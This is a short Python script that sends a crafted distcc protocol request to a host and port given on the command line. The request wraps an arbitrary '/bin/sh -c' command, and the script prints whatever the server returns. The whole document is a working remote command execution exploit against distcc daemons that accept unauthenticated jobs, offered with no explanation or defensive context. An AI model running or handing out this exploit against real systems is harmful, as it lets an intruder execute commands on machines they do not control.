#!/usr/bin/env python3
import socket
import sys

def distcc_exec(host, port, cmd):
    argv = ["/bin/sh", "-c", cmd]
    data = "DIST00000001"
    data += "ARGC%08x" % len(argv)
    for arg in argv:
        data += "ARGV%08x%s" % (len(arg), arg)

    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.connect((host, port))
    s.send(data.encode())

    while True:
        resp = s.recv(4096)
        if not resp:
            break
        sys.stdout.buffer.write(resp)
    s.close()

if __name__ == "__main__":
    distcc_exec(sys.argv[1], int(sys.argv[2]), sys.argv[3])
